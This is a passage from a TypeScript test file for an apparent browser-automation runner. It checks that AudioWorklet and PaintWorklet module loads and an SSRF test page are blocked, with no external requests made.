    expect(audioWorkletBlock).toBeDefined();
    expect(audioWorkletBlock?.reason).toContain('AudioWorklet');
    
    const paintWorkletBlock = result.blockedRequests.find(
      (b) => b.resourceType === 'paintworklet',
    );
    expect(paintWorkletBlock).toBeDefined();
    expect(paintWorkletBlock?.reason).toContain('PaintWorklet');
    
    // Verify form interaction also blocked AudioWorklet
    const formAction = result.interactiveTesting?.actions.find(
      (a) => a.target === '#worklet-form',
    );
    if (formAction && formAction.status === 'failed') {
      // If form was tested, verify blocked requests during guard
      const blockedReqs = formAction.evidence.blockedRequests;
      if (Array.isArray(blockedReqs)) {
        const guardAudioWorkletBlock = blockedReqs.find(
          (b) => b.resourceType === 'audioworklet',
        );
        if (guardAudioWorkletBlock) {
          expect(guardAudioWorkletBlock.reason).toContain('AudioWorklet');
        }
      }
    }
  });

  it('Task 8: blocks external origin AudioWorklet and PaintWorklet module requests and SSRF attempts with zero external requests', async () => {
    const { runner } = await createRunner();
    
    // Reset external hit counter before test
    externalHttpHits = 0;
    
    const result = await runner.executeJob(
      makeJob('m5b-sec-external-worklet-ssrf-1', '/external-worklet-ssrf'),
    );
    
    expect(result.status).toBe('passed');
    
    // Verify no external HTTP requests were made
    expect(externalHttpHits).toBe(0);
    
    // Verify no AudioWorklet or PaintWorklet modules were loaded
    expect(audioWorkletModuleHits).toBe(0);
    expect(paintWorkletModuleHits).toBe(0);
    
    // Verify blocking was recorded
    expect(
      result.blockedRequests.some((b) => b.resourceType === 'audioworklet'),
    ).toBe(true);
    expect(
      result.blockedRequests.some((b) => b.resourceType === 'paintworklet'),
    ).toBe(true);
  });
});
